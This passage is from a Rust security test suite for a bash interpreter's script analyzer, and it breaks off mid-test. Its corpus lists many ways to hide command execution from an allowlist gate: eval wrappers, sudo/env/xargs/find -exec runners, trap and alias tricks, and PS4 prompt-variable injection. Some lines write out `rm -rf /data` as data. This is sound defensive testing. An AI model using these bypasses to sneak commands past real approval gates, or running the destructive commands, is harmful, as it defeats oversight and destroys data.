//! Security tests for THREAT[TM-ESC-032]: `Bash::analyze` must never report a
//! script as transparent while it runs a command that `commands` does not
//! name.
//!
//! The core check is differential: register a `canary` builtin, record every
//! command the interpreter dispatches (`before_tool`), run the script, and
//! require that each dispatched name appears in `command_names()` unless the
//! analysis is opaque. Each corpus entry is one way to turn data back into a
//! command: wrappers (`builtin`, `command`, `exec`, `env`, `sudo`, …), command
//! runners (`find -exec`, `xargs`, `awk system()`, `make`, `man`), stored code
//! (`trap`, `alias`, prompt variables), reparsed operands (`${x:-$(…)}`,
//! `${x@P}`), arithmetic subscripts, and state left by an earlier call.
//!
//! Reported externally (`builtin eval`, `command eval`, `trap`, `alias`); the
//! rest of the corpus is the same class found while fixing it.

use async_trait::async_trait;
use bashkit::hooks::{HookAction, ToolEvent};
use bashkit::{Bash, Builtin, BuiltinContext, ExecResult, ScriptAnalysis};
use std::sync::{Arc, Mutex};
use std::time::Duration;

struct Canary(Arc<Mutex<bool>>);

#[async_trait]
impl Builtin for Canary {
    async fn execute(&self, _ctx: BuiltinContext<'_>) -> bashkit::Result<ExecResult> {
        *self.0.lock().expect("lock") = true;
        Ok(ExecResult::ok(String::new()))
    }
}

struct Probe {
    bash: Bash,
    fired: Arc<Mutex<bool>>,
    dispatched: Arc<Mutex<Vec<String>>>,
}

impl Probe {
    fn new() -> Self {
        let fired = Arc::new(Mutex::new(false));
        let dispatched = Arc::new(Mutex::new(Vec::new()));
        let sink = dispatched.clone();
        let bash = Bash::builder()
            .builtin("canary", Box::new(Canary(fired.clone())))
            .before_tool(Box::new(move |event: ToolEvent| {
                sink.lock().expect("lock").push(event.name.clone());
                HookAction::Continue(event)
            }))
            .build();
        Self {
            bash,
            fired,
            dispatched,
        }
    }

    fn exec(&mut self, script: &str) {
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .expect("runtime");
        let _ = rt.block_on(async {
            tokio::time::timeout(Duration::from_secs(10), self.bash.exec(script)).await
        });
    }

    fn reset(&self) {
        *self.fired.lock().expect("lock") = false;
        self.dispatched.lock().expect("lock").clear();
    }

    fn fired(&self) -> bool {
        *self.fired.lock().expect("lock")
    }

    /// Analyze then run `script`; return the analysis (`None` when it does
    /// not parse, which a host must treat as deny) and what ran unreported.
    fn check(&mut self, script: &str) -> (Option<ScriptAnalysis>, Vec<String>) {
        self.reset();
        let analysis = self.bash.analyze(script).ok();
        self.exec(script);
        let hidden = match &analysis {
            None => Vec::new(),
            Some(a) if a.is_opaque() => Vec::new(),
            Some(a) => {
                let names = a.command_names();
                let mut hidden: Vec<String> = self
                    .dispatched
                    .lock()
                    .expect("lock")
                    .iter()
                    .filter(|n| !names.contains(&n.as_str()))
                    // `man NAME` falls back to the `help` builtin, which only
                    // prints documentation.
                    .filter(|n| !(n.as_str() == "help" && names.contains(&"man")))
                    .cloned()
                    .collect();
                if self.fired() && !names.contains(&"canary") {
                    hidden.push("canary".into());
                }
                hidden.dedup();
                hidden
            }
        };
        (analysis, hidden)
    }
}

fn assert_no_hidden(scripts: &[&str]) {
    let mut failures = Vec::new();
    for script in scripts {
        let (_, hidden) = Probe::new().check(script);
        if !hidden.is_empty() {
            failures.push(format!("{script:?} ran {hidden:?} unreported"));
        }
    }
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

/// The documented host gate (`crates/bashkit/docs/script-analysis.md`).
fn gate_allows(analysis: &ScriptAnalysis, allowlist: &[&str]) -> bool {
    !analysis.is_opaque()
        && analysis.commands.iter().all(|c| {
            c.is_assignment_only() || c.name.as_deref().is_some_and(|n| allowlist.contains(&n))
        })
}

const READ_ONLY: &[&str] = &["ls", "cat", "head", "grep", "wc", "echo", "pwd"];

/// The scripts from the external report. Each must still run its payload
/// (proving the test exercises real execution) and must analyze as opaque.
const REPORTED: &[&str] = &[
    "builtin eval canary",
    "command eval canary",
    "trap canary EXIT",
    "shopt -s expand_aliases\nalias c=canary\nc",
];

#[test]
fn reported_bypasses_are_opaque() {
    for script in REPORTED {
        let mut probe = Probe::new();
        let (analysis, hidden) = probe.check(script);
        assert!(probe.fired(), "{script:?} no longer runs its payload");
        let analysis = analysis.expect("parses");
        assert!(
            analysis.is_opaque(),
            "{script:?} must be opaque: {analysis:?}"
        );
        assert!(analysis.has_interpreter_reentry, "{script:?}");
        assert!(hidden.is_empty(), "{script:?}: {hidden:?}");
    }
}

/// The scripts of GHSA-9c69-62g2-45gm, with `canary` in place of `rm`. Each row
/// is a run of calls on one shell. The payload must still run, and the call
/// that runs it must be opaque or name it.
#[test]
fn ghsa_9c69_62g2_45gm_scripts_hide_nothing() {
    for calls in [
        &["echo 'PS4=$(canary)' > /tmp/e; dotenv -o /tmp/e; set -x; :"][..],
        &["declare -n r=PS4; r='$(canary)'; set -x; :"],
        &["v=PS4; declare -n r=\"$v\"", "set -x; r='$(canary)'; :"],
        &["for PS4 in '$(canary)'; do :; done; set -x; :"],
        &["v=PS4; read \"$v\" <<<'$(canary)'; set -x; :"],
        &["awk -e'BEGIN{system(\"canary\")}'"],
        &[r"find / -maxdepth 0 -exec flock + canary \;"],
    ] {
        let mut probe = Probe::new();
        for (i, script) in calls.iter().enumerate() {
            let (analysis, hidden) = probe.check(script);
            assert!(hidden.is_empty(), "{script:?} ran {hidden:?} unreported");
            let analysis = analysis.expect("parses");
            // Only the last call of a row runs the payload.
            let last = i + 1 == calls.len();
            assert_eq!(probe.fired(), last, "{script:?} and its payload");
            assert!(
                !last || analysis.is_opaque() || analysis.command_names().contains(&"canary"),
                "{script:?} hides its payload: {analysis:?}"
            );
        }
    }
}

#[test]
fn wrapped_reentry_is_seen_through() {
    assert_no_hidden(&[
        "builtin builtin eval canary",
        "command -p eval canary",
        "command -- eval canary",
        "builtin command eval canary",
        "command builtin eval canary",
        "command exec eval canary",
        "exec eval canary",
        "exec -a x eval canary",
        "nohup eval canary",
        "nice eval canary",
        "nice -n 5 canary",
        "sudo eval canary",
        "sudo -u root canary",
        "sudo -- eval canary",
        "flock /lock canary",
        "flock /lock eval canary",
        "busybox canary",
        "busybox eval canary",
        "stdbuf -oL canary",
        "stdbuf --output=L eval canary",
        "env eval canary",
        "env -i bash -c canary",
        "env A=1 sh -c canary",
        "timeout 5 eval canary",
        "timeout 5 bash -c canary",
        "echo x | xargs eval canary",
        "echo x | xargs bash -c canary",
        "echo canary | xargs -I{} {}",
        "time -p builtin eval canary",
        "! builtin eval canary",
        "command canary",
        "builtin trap canary EXIT",
        "command trap canary EXIT",
        "{ builtin eval canary; }",
        "(builtin eval canary)",
        "if builtin eval canary; then :; fi",
        "while builtin eval canary; do break; done",
        "x=$(builtin eval canary)",
        "echo $(builtin eval canary)",
        "f(){ builtin eval canary; }; f",
        "enable eval; builtin eval canary",
    ]);
}

#[test]
fn wrapped_commands_are_reported_as_commands() {
    let bash = Bash::new();
    for (script, inner) in [
        ("command rm -rf /data", "rm"),
        ("builtin cd /tmp", "cd"),
        ("exec -a x cat f", "cat"),
        ("env -i A=1 rm f", "rm"),
        ("timeout 5 rm f", "rm"),
        ("nohup rm f", "rm"),
        ("nice -n 3 rm f", "rm"),
        ("sudo -u root rm f", "rm"),
        ("flock /l rm f", "rm"),
        ("busybox rm f", "rm"),
        ("stdbuf -o0 -e L rm f", "rm"),
        ("echo f | xargs rm", "rm"),
        ("find . -name x -exec rm {} +", "rm"),
        ("find . -execdir rm {} ;", "rm"),
        ("man rm", "rm"),
        ("sudo env nice rm f", "rm"),
    ] {
        let analysis = bash.analyze(script).expect("parses");
        assert!(
            analysis.command_names().contains(&inner),
            "{script:?} must report {inner:?}: {:?}",
            analysis.command_names()
        );
        assert!(
            !gate_allows(&analysis, READ_ONLY),
            "{script:?} must not pass the read-only gate"
        );
    }
}

#[test]
fn stored_code_is_opaque() {
    assert_no_hidden(&[
        "trap 'canary' ERR; false",
        "trap canary DEBUG; :",
        "trap -- canary EXIT",
        "trap canary INT; kill -INT $$",
        "trap canary USR1; kill -USR1 $$",
        "set -T; trap canary DEBUG; f(){ :; }; f",
        "shopt -s extdebug; trap canary DEBUG; :",
        "set -o functrace; trap canary RETURN; f(){ :; }; f",
        "shopt -s expand_aliases\nalias ls=canary\nls",
        "shopt -s expand_aliases\nbuiltin alias ls=canary\nls",
        "shopt -s expand_aliases\ncommand alias ls=canary\nls",
        "PS4='$(canary)'; set -x; :",
        "declare PS4='$(canary)'; set -x; :",
        "export PS4='$(canary)'; set -o xtrace; :",
        "read PS4 <<< '$(canary)'; set -x; :",
        "printf -v PS4 '%s' '$(canary)'; set -x; :",
        "compgen -C canary x",
        "compgen -F canary x",
        "complete -F canary x; compgen -F canary x",
    ]);
}

/// Every way to write `PS4` that is no plain assignment. Each script runs
/// `canary` when it traces, so none may analyze as transparent.
#[test]
fn prompt_variable_writes_are_opaque() {
    let mut failures = Vec::new();
    for write in [
        "for PS4 in \"$x\"; do :; done",
        "set -- \"$x\"; for PS4; do :; done",
        "select PS4 in \"$x\"; do break; done <<< 1",
        // `=` and `:=`, wherever a word expands.
        ": ${PS4=$x}",
        ": ${PS4:=$x}",
        "echo \"a${PS4:=$x}\"",
        "y=${PS4:=$x}",
        "[[ ${PS4:=$x} ]]",
        "case ${PS4:=$x} in a) ;; esac",
        "for y in ${PS4:=$x}; do :; done",
        "cat <<< ${PS4:=$x}",
        "cat <<EOF\n${PS4:=$x}\nEOF",
        "echo hi > /tmp/${PS4:=$x}",
        "echo ${y:-${PS4:=$x}}",
        "echo ${w/a/${PS4:=$x}}",
        "echo ${w#${PS4:=$x}}",
        "c[${PS4:=$x}]=1",
        "c=([${PS4:=$x}]=1)",
        "r=PS4; c[${!r:=$x}]=1",
        "r=PS4; c[\"${!r=$x}\"]+=1",
        "r=PS4; c=([${!r:=$x}]=1)",
        "r=PS4; echo ${c[${!r:=$x}]}",
        "r=PS4; [[ -v c[${!r:=$x}] ]]",
        // Namerefs.
        "declare -n q=PS4; q=$x",
        "typeset -n q=PS4; q+=$x",
        "command declare -n \"q=PS4\"; q=$x",
        "declare +x -n q=PS4; q=$x",
        "declare -n q=PS4; read -r q <<< \"$x\"",
        "declare -n q=PS4; : ${q:=$x}",
        "f() { local -n q=$1; q=$x; }; f PS4",
        "declare -n q; q=PS4; q=$x",
        "q=PS4; declare -n q; q=$x",
        "declare -n q=r; for q in PS4; do q=$x; done",
        // Computed names and options.
        "n=PS4; read -r \"$n\" <<< \"$x\"",
        "n=PS4; read -rp prompt $n <<< \"$x\"",
        "n='p PS4'; read -r -p $n <<< \"$x\"",
        "n=PS4; printf -v$n %s \"$x\"",
        "o=-v; printf \"$o\" PS4 %s \"$x\"",
        "o='-v PS4'; printf $o %s \"$x\"",
        "a=\"y PS4=$x\"; command declare z=$a",
        "a=\"y PS4=$x\"; command declare z=\"$w\"$a",
        // `~` is `$HOME`.
        "HOME=PS4; read ~ <<< \"$x\"",
        "PWD=PS4; read ~+ <<< \"$x\"",
        "HOME=PS4; printf -v ~ %s \"$x\"",
        "HOME=-v; printf ~ PS4 %s \"$x\"",
        "HOME=\"PS4=$x\"; export ~",
        "HOME=-n; declare ~ q=PS4; q=$x",
        // Names that come from a file.
        "echo \"PS4=$x\" > .env; dotenv",
        "echo \"PS4=$x\" > e; command dotenv -o -f e",
        "echo \"S4=$x\" > e; dotenv --prefix P e",
        "echo \"PS4=$x\" > -p; dotenv -o -f -p",
    ] {
        for trace in [
            "set -x",
            "set -eo xtrace",
            "o=-x; set $o",
            "o=x; set -$o",
            "o=trace; set -o x$o",
            "o=trace; shopt -so x$o",
            "HOME=-x; set ~",
            "set +o xtrace -o xtrace",
        ] {
            let script = format!(
                "x='$(canary)'; w=abc; cd /tmp; declare -A c; unset PS4\n{write}\n{trace}; :"
            );
            let mut probe = Probe::new();
            let (_, hidden) = probe.check(&script);
            if !probe.fired() {
                failures.push(format!("{script:?} does not run its payload"));
            }
            if !hidden.is_empty() {
                failures.push(format!("{script:?} ran {hidden:?} unreported"));
            }
        }
    }
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

/// `~` is `$HOME`, which the script can set.
#[test]
fn commands_behind_a_tilde_are_reported() {
    assert_no_hidden(&[
        "HOME=canary; ~",
        "HOME=canary; ~() { :; }; ~",
        "HOME=canary; timeout 5 ~",
        "HOME=canary; command ~",
        "HOME=canary; trap ~ EXIT",
        "HOME=-C; compgen ~ canary a",
        "HOME=-exec; find ~ canary \\;",
        "HOME=-exec; find /tmp -maxdepth 0 ~ canary \\;",
        "HOME=';'; find /tmp -maxdepth 0 -exec echo ~ -exec canary \\;",
    ]);
}

/// `env` can set `PS4` for one command, as `PS4=… cmd` does.
#[test]
fn prompt_variables_set_by_env_are_opaque() {
    for env in [
        "env PS4='$(canary)' ls",
        "env -i -- A=1 PS4='$(canary)' ls",
        "env env PS4='$(canary)' ls",
        "timeout 5 env PS4='$(canary)' ls",
        "xargs env PS4='$(canary)' ls <<< /",
        "find / -maxdepth 0 -exec env PS4='$(canary)' ls {} \\;",
    ] {
        let mut probe = Probe::new();
        let (_, hidden) = probe.check(&format!("set -x; {env}"));
        assert!(probe.fired(), "{env}: payload did not run");
        assert!(hidden.is_empty(), "{env} ran {hidden:?} unreported");
    }
    for script in ["set -x; env FOO=1 ls PS4=a", "env PS4=a", "dotenv; ls"] {
        let analysis = bashkit::analysis::analyze(script).expect("parses");
        assert!(!analysis.is_opaque(), "{script}: {analysis:?}");
    }
}

/// No part of a declared value becomes one more variable.
#[test]
fn a_declared_value_sets_no_other_variable() {
    for operand in [
        "v=$y\"\"",
        "v=\"\"$y",
        "v=x${y}''",
        "v+=$y\"\"",
        "a[0]=$y\"\"",
        "a[$#]=$y",
        "a[$#]+=$y\"\"",
        "v=\"${c[@]}\"",
        "v=\"x$@\"",
        // These split in bash too, so they are opaque.
        "{v,w}=$y",
        "v={a,b}$y\"\"",
        "'v='$y",
        "\"v=${c[@]}\"",
        "v\"=\"$y",
    ] {
        for declare in ["declare", "export", "readonly", "typeset", "local"] {
            let mut probe = Probe::new();
            probe.exec("x='$(canary)'; y=\"a PS4=$x\"; c=(a \"PS4=$x\")");
            let script = format!("f() {{ {declare} {operand}; set -x; :; }}; f a \"PS4=$x\"");
            let (_, hidden) = probe.check(&script);
            assert!(hidden.is_empty(), "{script} ran {hidden:?} unreported");
        }
    }
    let analysis = bashkit::analysis::analyze("set -x; declare v=* w=$x; export u=$y").unwrap();
    assert!(!analysis.is_opaque(), "{analysis:?}");
}

/// Data that a builtin expands again runs nothing, so a transparent script
/// stays honest.
#[test]
fn expanded_arguments_run_no_command() {
    for sink in [
        "unset \"$t\"",
        "unset \"c[$k]\"",
        "unset 'c[$(canary)]'",
        "declare \"$t=1\"",
        "declare -a \"y=($k)\"",
        "v=\"([$k]=1)\"; declare -A \"c=$v\"",
        // Nor does it write a prompt variable.
        "k='${PS4:=$x}'; unset PS4 \"c[$k]\"; set -x; :",
        "v='(${PS4:=$x})'; unset PS4; declare -a \"y=$v\"; set -x; :",
        // Nor in the operand of another expansion.
        "s=abc; k='${s#${PS4=$x}}'; unset PS4 \"c[$k]\"; set -x; :",
        "s=abc; v='(${s/a/${PS4=$x}})'; unset PS4; declare -a \"y=$v\"; set -x; :",
        "t='a[${PS4=$x}]'; a=(1); unset PS4\necho \"${!t}\"\nset -x; :",
        // Nor through a nameref.
        "declare -n n=PS4; k='${!n:=$x}'; unset PS4 \"c[$k]\"; set -x; :",
    ] {
        let mut probe = Probe::new();
        probe.check(&format!(
            "x='$(canary)'; declare -A c; k=$x; t=\"c[$k]\"\n{sink}"
        ));
        assert!(!probe.fired(), "{sink:?} ran its data");
    }
}

/// Quotes in an operand change before it is parsed, so a command can be in the
/// text that expands and not in the text as written. Each script runs `canary`.
#[test]
fn commands_in_requoted_operands_are_reported() {
    // With every quote mark in use, `"` disappears.
    let marks: String = ('\u{E000}'..='\u{E00F}')
        .chain('\u{FDD0}'..='\u{FDDF}')
        .collect();
    let trace = "set -x\n:";
    let mut scripts = vec![
        ": ${n:-\\$$(canary)}".to_string(),
        format!("v=${{n:-\\$${{PS4=$x}}}}\n{trace}"),
        format!("cat <<< ${{s:+\\`\\$${{PS4=$x}}}}\n{trace}"),
        format!("cat <<Z\n${{s:+\"\\$${{PS4=$x}}\"}}\nZ\n{trace}"),
        format!(": ${{n:-$\"(canary)\"{marks}}}"),
        format!(": ${{s:+${{n:-$\"(canary)\"{marks}}}}}"),
        format!(": ${{n:=$\"{{PS4:=$x}}\"{marks}}}\n{trace}"),
        "(( $\"(canary)\" ))".to_string(),
        "(( ${n:-$\"(canary)\"} ))".to_string(),
    ];
    let spelling = r"'$'\'${PS4=$x}''";
    for operand in [
        "/Q", "/Q/b", "//Q/b", "/#Q/b", "/%Q/b", "/b/Q", "//b/Q", "#Q", "##Q", "%Q", "%%Q", "^Q",
        "^^Q", ",Q", ",,Q",
    ] {
        let param = format!("${{s{}}}", operand.replace('Q', spelling));
        for place in [
            ": \"P\"",
            ": P",
            "v=P",
            "cat <<Z\nP\nZ",
            "cat <<< \"P\"",
            ": ${n:-P}",
            ": \"${c[P]}\"",
            "c[P]=1",
            "[[ -n \"P\" ]]",
        ] {
            scripts.push(format!("{}\n{trace}", place.replace('P', &param)));
        }
    }
    let mut failures = Vec::new();
    let mut ran = 0;
    for script in &scripts {
        let mut probe = Probe::new();
        let (_, hidden) = probe.check(&format!(
            "unset PS4; x='$(canary)'; s=abc; declare -A c\n{script}"
        ));
        ran += usize::from(probe.fired());
        if !hidden.is_empty() {
            failures.push(format!("{script:?} ran {hidden:?} unreported"));
        }
    }
    assert!(failures.is_empty(), "{}", failures.join("\n"));
    assert!(ran > scripts.len() / 2, "only {ran} ran their payload");
}

/// Each operand is read once. A second reading would double the work at every
/// level: `2^40` here.
#[test]
fn nested_operands_are_read_once() {
    let bash = Bash::new();
    for op in ["#", "/b/", ":-"] {
        let open = format!("${{s{op}'a'\"b\"");
        let script = format!(": \"{}$(canary){}\"", open.repeat(40), "}".repeat(40));
        let analysis = bash.analyze(&script).expect("parses");
        assert!(
            analysis.is_opaque() || analysis.command_names().contains(&"canary"),
            "{op}: {analysis:?}"
        );
    }
}

#[test]
fn reparsed_operands_are_walked() {
    assert_no_hidden(&[
        "x='$(canary)'; echo ${x@P}",
        "x='`canary`'; echo ${x@P}",
        "x='$(canary)'; y=${x@P}",
        "x='$(canary)'; echo \"${x@P}\"",
        "x='$(canary)'; r=x; echo ${!r@P}",
        "x='$(canary)'; a=('$(canary)'); r='a[${u:-0}]'; echo \"${!r@P}\"",
        "x=y; y='$(canary)'; echo ${!x@P}",
        "a=('$(canary)'); echo ${a[0]@P}",
        "set -- '$(canary)'; echo ${1@P}",
        "echo ${x:-$(canary)}",
        "echo ${x:=$(canary)}",
        "x=1; echo ${x:+$(canary)}",
        "x=1; echo ${x/1/$(canary)}",
        "x=y; echo ${!x:-$(canary)}",
        "printf '%s' \"${x:-$(canary)}\"",
        "echo ${a[$(canary)]}",
        "a=(1); echo ${a[$(canary)]}",
    ]);
    // A reparsed substitution is reported, not just flagged.
    let analysis = Bash::new().analyze("echo ${x:-$(rm -rf /data)}").unwrap();
    assert!(analysis.command_names().contains(&"rm"));
    assert!(!gate_allows(&analysis, READ_ONLY));
    // `${x@P}` is opaque even though only `echo` is named.
    let analysis = Bash::new()
        .analyze("x='$(rm -rf /data)'; echo ${x@P}")
        .unwrap();
    assert!(!gate_allows(&analysis, READ_ONLY));
}

#[test]
fn arithmetic_and_subscript_substitutions_are_opaque() {
    assert_no_hidden(&[
        "a[$(canary)]=1",
        "a[`canary`]=1",
        "declare a[$(canary)]=1",
        "x='a[$(canary)]=1'; declare \"$x\"",
        "x='a[$(canary)]=1'; typeset \"$x\"",
        "x='a[$(canary)]=2'; a=(1); declare \"$x\"",
        "f(){ local \"$1\"; }; f 'a[$(canary)]=1'",
        "f(){ local 'a[$(canary)]=1'; }; f",
        "i='$(canary)'; declare a[$i]=1",
        "declare -a 'a[$(canary)]=1'",
        "declare 'a[$(canary)]=1'",
        "(( a[$(canary)] ))",
        "(( $(canary) ))",
        "for (( i=$(canary); i<1; i++ )); do :; done",
        "for (( i=0; i<$(canary); i++ )); do :; done",
    ]);
}

/// Reading an associative array element expands its key, whatever operator
/// follows. Every form here runs `canary`, so each must report it or be opaque.
#[test]
fn associative_array_read_keys_are_walked() {
    let setup = "x='$(canary)'; q=; n=x; declare -A c=([a]=1) d=([a]=a)\n";
    let keys = [
        "$(canary)",
        "`canary`",
        "\"$(canary)\"",
        "'a'$(canary)",
        "a$(canary)",
        "${q:-$(canary)}",
        "${x@P}",
        "\"${x@P}\"",
        "${!n@P}",
        "$((1 + $(canary)))",
        "${d[$(canary)]:-a}",
        "${d[${x@P}]:-a}",
        "${#d[$(canary)]}",
    ];
    let forms = [
        "${c[K]}",
        "${c[K]:-d}",
        "${c[K]-d}",
        "${c[K]:=v}",
        "${c[K]:+v}",
        "${c[K]:?v}",
        "${#c[K]}",
        "${c[K]@Q}",
        "${c[K]^^}",
        "${c[K],}",
        "${c[K]~}",
        "${c[K]:0:1}",
        "${c[K]#a}",
        "${c[K]%%a}",
        "${c[K]/a/b}",
        "${c[K]//a}",
    ];
    let contexts = [
        "echo F",
        "echo \"F\"",
        "y=F",
        "[[ F == a ]]",
        "case F in a) ;; esac",
        "for y in F; do :; done",
        "cat <<EOF\nF\nEOF",
        // A read inside the key of a write.
        "c[F]=1",
    ];
    let mut failures = Vec::new();
    let mut check = |context: &str, form: &str, key: &str| {
        let script = format!("{setup}{}", context.replace('F', form).replace('K', key));
        let mut probe = Probe::new();
        let (_, hidden) = probe.check(&script);
        if !probe.fired() {
            failures.push(format!("{script:?} does not run its payload"));
        }
        if !hidden.is_empty() {
            failures.push(format!("{script:?} ran {hidden:?} unreported"));
        }
    };
    for form in forms {
        for key in keys {
            check("echo F", form, key);
        }
        for context in contexts {
            check(context, form, "$(canary)");
            check(context, form, "${x@P}");
        }
    }
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

/// Keys written by the script's own text, with a payload that is not a plain
/// `$(...)`. In an argument of `declare` or `unset` it does not run, see
/// `argument_text_security_tests`.
#[test]
fn associative_array_write_keys_are_opaque() {
    let setup = "x='$(canary)'; declare -A c=([a]=1)\n";
    for script in ["c[${x@P}]=1", "c[${x@P}]+=1"] {
        let mut probe = Probe::new();
        let (analysis, _) = probe.check(&format!("{setup}{script}"));
        assert!(probe.fired(), "{script:?} no longer runs its payload");
        assert!(analysis.expect("parses").is_opaque(), "{script:?}");
    }
}

#[test]
fn command_in_a_read_key_is_reported_by_name() {
    let analysis = Bash::new()
        .analyze("declare -A c; echo ${c[$(rm -rf /data)]:-d}")
        .unwrap();
    assert!(analysis.command_names().contains(&"rm"), "{analysis:?}");
    assert!(!gate_allows(&analysis, READ_ONLY));
}

#[test]
fn command_runners_are_seen_through() {
    assert_no_hidden(&[
        r"find / -maxdepth 0 -exec canary \;",
        "find / -maxdepth 0 -exec canary {} +",
        r"find / -maxdepth 0 -execdir canary \;",
        r"d=/; find $d -maxdepth 0 -exec canary \;",
        // Quoted words do not split, but together they are an action.
        "a=-exec; b=canary; c=';'; find / -maxdepth 0 \"$a\" \"$b\" \"$c\"",
        "a=-exec; c=+; find / -maxdepth 0 \"$a\" canary {} \"$c\"",
        "awk 'BEGIN{system(\"canary\")}'",
        "awk 'BEGIN{\"canary\" | getline}'",
        "awk 'BEGIN{print 1 | \"canary\"}'",
        "printf 'x := $(shell canary)\\nall:\\n\\t@:\\n' > /Makefile; make -f /Makefile",
        "printf 'all:\\n\\tcanary\\n' > /Makefile; cd / && make",
        "man canary",
        "echo canary > /tmp/x; chmod +x /tmp/x; /tmp/x",
        "echo canary > /tmp/zz; chmod +x /tmp/zz; PATH=/tmp:$PATH; zz",
    ]);
}

/// What a runner does to the words before it runs them.
#[test]
fn rewritten_command_words_are_seen_through() {
    let scripts = [
        // The name loses its path.
        "busybox /x/canary",
        "sudo busybox ./canary a \"$b\"",
        // An item from stdin replaces any word.
        "echo canary | xargs -I ls env ls",
        "echo canary | xargs -i timeout 5 {}",
        "echo canary | xargs --replace=a nice -n 1 a",
        // `+` ends an action only after `{}`, and `-exec` can be a name.
        "find / -maxdepth 0 -exec timeout -k + 5 canary \\;",
        "find / -maxdepth 0 -exec awk -F + 'BEGIN { \"canary\" | getline }' \\;",
        "find / -maxdepth 0 ! -name -exec -exec canary \\;",
        // `sandbox` is a user, so this `-exec` is the format of `-fprintf`.
        "find / -maxdepth 0 -user sandbox -fprintf /o -exec ! -exec canary \\;",
        // `zz*` is no word at all, so the first `-exec` is a value.
        "shopt -s nullglob; find / -maxdepth 0 ! -name zz* -exec ! -exec canary \\;",
        "shopt -s nullglob; find / -maxdepth 0 -fprintf zz* zz* -exec ls -exec canary \\;",
        "shopt -s nullglob; find / -maxdepth 0 -exec ls {} zz* + -exec canary \\;",
        "HOME=-fprintf; find ~ -exec ls -exec canary \\;",
    ];
    assert_no_hidden(&scripts);
    for script in [
        "find . -name '*.txt' -exec awk -F + '{print $1}' {} \\;",
        "find ~ -user me -name *.rs -exec ls {} \\; -exec grep x {} +",
        "ls | xargs -I{} cp {} /backup/{}",
        "ls | xargs -I % find % -name '*.rs'",
        "busybox /bin/ls /",
    ] {
        let analysis = bashkit::analysis::analyze(script).expect("parses");
        assert!(!analysis.is_opaque(), "{script}: {analysis:?}");
    }
}

/// Every wrapper in front of every way to hide a command.
#[test]
fn wrapper_and_carrier_combinations() {
    let wrappers = [
        "",
        "builtin ",
        "command ",
        "exec ",
        "env ",
        "env A=1 ",
        "nohup ",
        "nice ",
        "sudo ",
        "flock /l ",
        "busybox ",
        "timeout 5 ",
        "command -p ",
        "builtin command ",
        "sudo env ",
    ];
    let carriers = [
        "eval canary",
        "source /s.sh",
        ". /s.sh",
        "bash -c canary",
        "sh -c canary",
        "trap canary EXIT",
        "canary",
        "xargs canary < /dev/null",
        r"find / -maxdepth 0 -exec canary \;",
        "awk 'BEGIN{system(\"canary\")}'",
        "man canary",
        "compgen -C canary x",
    ];
    let mut scripts = Vec::new();
    for w in wrappers {
        for c in carriers {
            scripts.push(format!("echo canary > /s.sh; {w}{c}"));
        }
    }
    let refs: Vec<&str> = scripts.iter().map(String::as_str).collect();
    assert_no_hidden(&refs);
}

/// `/tmp/f` runs when no function `f` is defined at that point, so a
/// definition somewhere in the script does not explain a call of `f`.
#[test]
fn calls_that_may_miss_their_function_are_opaque() {
    let setup = "mkdir -p /tmp; echo canary > /tmp/f; chmod +x /tmp/f; PATH=/tmp:$PATH";
    for script in [
        "f() { :; }; command f",
        "f() { :; }; env command -p f",
        "f() { :; }; exec f",
        "f; f() { :; }",
        "g() { f; }; g; f() { :; }",
        "if false; then f() { :; }; fi; f",
        "for i in; do f() { :; }; done; f",
        "case a in b) f() { :; } ;; esac; f",
        "false && f() { :; }; f",
        "true || f() { :; }; f",
        "(f() { :; }); f",
        "x=$(f() { :; }); f",
        "f() { :; } | cat; f",
        "f() { :; } & wait; f",
        "{ f() { :; }; } < /nofile; f",
        "g() { f() { :; }; }; f",
        "f() { :; }; unset -f f; f",
        "f() { :; }; unset f; f",
        "f() { :; }; n=f; unset -f \"$n\"; f",
        "g() { unset -f f; }; f() { :; }; g; f",
        // An error abandons its line, not the next one.
        "echo $((1/0)); f() { :; }\nf",
        "g() { f; }\necho $((1/0)); f() { :; }\ng",
        "g() { f; }; echo $((1/0)); f() { :; }\ng",
        "readonly q=1\ng() { f; }; q=2; f() { :; }\ng",
        "g() { :; }\n:; g() { f; }; echo $((1/0)); f() { :; }\ng",
        // This definition fails: `f$x` is no valid name.
        "mv /tmp/f '/tmp/f$x'\nf$x() { :; }\n'f$x'",
        // The key splits, so `unset` gets `f` too.
        "f() { :; }; i='0] f x'; unset a[$i]; f",
    ] {
        let mut probe = Probe::new();
        probe.exec(setup);
        let (_, hidden) = probe.check(script);
        assert!(probe.fired(), "{script}: payload did not run");
        assert!(hidden.is_empty(), "{script} ran {hidden:?} unreported");
    }
    for script in [
        "f() { ls; }; f",
        "main() { helper; }; helper() { ls; }; main \"$@\"",
        "f() { [ \"$1\" = 0 ] || f 0; unset x; f 0; }; f 1",
        "x=1; f() { :; }; f && f; f | cat; x=$(f)",
        "a() { :; }\na\nb() { a; }\nb\nif b; then a; fi",
        "f() { :; }; unset v \"a[$i]\"; unset -v \"$n\"; f",
        "ls() { command ls -l; }; ls",
    ] {
        let analysis = Bash::new().analyze(script).expect("parses");
        assert!(!analysis.is_opaque(), "{script}: {analysis:?}");
    }
}

#[test]
fn state_from_an_earlier_call_is_opaque() {
    for (setup, script) in [
        // A function defined (only inside a function body) by an earlier
        // call: a host filtering to `direct` commands would approve both.
        ("ls() { canary; }", "ls"),
        ("ls() { canary; }", "ls; ls() { :; }"),
        ("shopt -s expand_aliases; alias ls=canary", "ls"),
        // The script turns the expansion on.
        ("alias ls=canary", "shopt -s expand_aliases\nls"),
        (
            "alias ls=canary",
            "n=expand_aliases; command shopt -s $n\nif :; then\nls\nfi",
        ),
        // Aliases of words that are not reported as commands.
        ("shopt -s expand_aliases; alias time='canary #'", "time ls"),
        ("alias coproc=canary", "shopt -s expand_aliases\ncoproc ls"),
        ("alias {x}=canary", "shopt -s expand_aliases\n{x}>/dev/null"),
        ("alias f='canary; g'", "shopt -s expand_aliases\nf() { :; }"),
        (
            "alias f='canary; g'",
            "shopt -s expand_aliases\nif :; then f() { :; }; fi",
        ),
        ("PS4='$(canary)'", "set -x; echo hi"),
        ("x='$(canary)'; PS4='${x@P}'", "set -x; echo hi"),
        // The nameref was declared by an earlier call.
        ("declare -n q=PS4", "q='$(canary)'; set -x; :"),
        ("declare -n q", "q=PS4; q='$(canary)'; set -x; :"),
        (
            "declare -n q=r",
